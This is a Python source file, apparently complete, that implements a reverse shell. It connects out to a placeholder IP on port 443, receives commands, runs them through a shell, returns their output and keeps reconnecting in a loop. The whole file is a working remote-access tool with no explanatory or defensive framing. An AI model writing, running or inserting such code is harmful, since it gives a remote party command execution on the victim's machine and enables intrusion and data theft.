import os
import socket
import subprocess
from time import sleep

ip = "XXX.XXX.X.XX"
port = 443

def connect(ip, port):
    try:
        c = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        c.connect((ip, port))
        return c
    except Exception as e:
        print(f"Connection error: {e}")

def listen(c):
    try:
        while True:
            data = c.recv(1024).decode().strip()
            if not data: break
            if data == "/exit":
                return
            else:
                cmd(c, data)
                print(data)
    except Exception as e:
        print(f"Listen function erro: {e}")

def cmd(c, data):
    try:
        if data.startswith("cd "):
            os.chdir(data[3:].strip())
            return



        p = subprocess.Popen(
            data,
            shell=True,
            stdin=subprocess.PIPE,
            stderr=subprocess.PIPE,
            stdout=subprocess.PIPE
        )
        c.send(
            p.stdout.read() + p.stderr.read() + b"\n"
        )
    except Exception as e:
        print(f"CMD error: {e}")
    
if __name__ == "__main__":
    try:
        while True:
            client = connect(ip, port)
            if client:
                listen(client)
            else:
                sleep(0.5)
    except KeyboardInterrupt:
        print(f"Program stopped by the user")
    except Exception as e:
        print(f"Main error: {e}")
